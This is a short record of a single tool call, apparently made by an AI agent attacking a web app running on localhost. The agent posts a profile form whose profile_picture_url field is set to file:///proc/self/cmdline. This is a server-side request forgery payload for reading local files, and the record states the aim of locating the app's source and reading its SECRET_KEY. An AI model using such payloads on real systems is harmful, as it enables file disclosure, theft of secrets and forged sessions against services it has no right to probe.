# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, read /proc/self/cmdline to find app path then read source for SECRET_KEY","directly_call_identifier":"ssrf_file_read_cmdline","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"first_name=Test\u0026last_name=User\u0026email=test@example.com\u0026profile_picture_url=file:///proc/self/cmdline","content-type":"application/x-www-form-urlencoded","headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3R1c2VyIn0.apTpHw.c7-Gw8_bZzuEJD5ZLl5nZFlEZ8w","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32794/profile"}}
```

